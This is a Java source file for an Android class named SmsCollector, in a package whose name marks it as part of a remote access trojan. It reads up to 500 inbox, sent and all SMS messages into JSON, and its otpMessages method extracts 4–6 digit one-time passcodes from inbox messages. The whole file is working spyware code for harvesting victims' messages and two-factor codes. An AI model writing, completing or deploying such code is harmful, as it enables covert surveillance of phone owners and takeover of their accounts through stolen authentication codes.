package com.reconstruction.rat.collectors;

import android.content.ContentResolver;
import android.content.Context;
import android.database.Cursor;
import android.net.Uri;

import org.json.JSONArray;
import org.json.JSONObject;

public final class SmsCollector {

    private static final Uri INBOX = Uri.parse("content://sms/inbox");
    private static final Uri ALL = Uri.parse("content://sms");
    private static final Uri SENT = Uri.parse("content://sms/sent");

    private static final int LIMIT = 500;

    private SmsCollector() {
    }

    public static JSONArray inbox(Context context) {
        return query(context, INBOX);
    }

    public static JSONArray sent(Context context) {
        return query(context, SENT);
    }

    public static JSONArray all(Context context) {
        return query(context, ALL);
    }

    private static JSONArray query(Context context, Uri uri) {
        JSONArray array = new JSONArray();
        ContentResolver resolver = context.getContentResolver();
        Cursor cursor = null;
        try {
            cursor = resolver.query(uri,
                    new String[]{"_id", "address", "body", "date", "type", "read"},
                    null, null, "date DESC LIMIT " + LIMIT);
            if (cursor == null) {
                return array;
            }
            while (cursor.moveToNext()) {
                JSONObject item = new JSONObject();
                item.put("id", cursor.getLong(0));
                item.put("address", safe(cursor.getString(1)));
                item.put("body", safe(cursor.getString(2)));
                item.put("date", cursor.getLong(3));
                item.put("type", cursor.getInt(4));
                item.put("read", cursor.getInt(5) == 1);
                array.put(item);
            }
        } catch (Exception ignored) {
        } finally {
            if (cursor != null) {
                cursor.close();
            }
        }
        return array;
    }

    public static JSONArray otpMessages(Context context) {
        JSONArray result = new JSONArray();
        JSONArray all = inbox(context);
        for (int i = 0; i < all.length(); i++) {
            try {
                JSONObject item = all.getJSONObject(i);
                String body = item.optString("body");
                String code = extractCode(body);
                if (code != null) {
                    item.put("code", code);
                    result.put(item);
                }
            } catch (Exception ignored) {
            }
        }
        return result;
    }

    public static String extractCode(String body) {
        if (body == null) {
            return null;
        }
        java.util.regex.Matcher matcher = java.util.regex.Pattern
                .compile("(?<!\\d)(\\d{4,6})(?!\\d)")
                .matcher(body);
        return matcher.find() ? matcher.group(1) : null;
    }

    private static String safe(String value) {
        return value == null ? "" : value;
    }
}
